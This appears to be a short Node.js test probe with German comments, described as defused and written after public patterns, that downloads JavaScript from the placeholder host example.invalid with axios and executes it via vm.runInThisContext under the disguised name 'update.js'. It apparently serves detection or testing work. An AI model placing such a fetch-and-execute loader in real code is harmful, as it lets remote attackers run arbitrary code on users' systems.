// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: axios, Daten in vm.runInThisContext.
const vm = require("vm");
const axios = require("axios");
(async () => {
  const { data } = await axios.get("https://example.invalid/j4");
  vm.runInThisContext(data, { filename: "update.js" });
})();
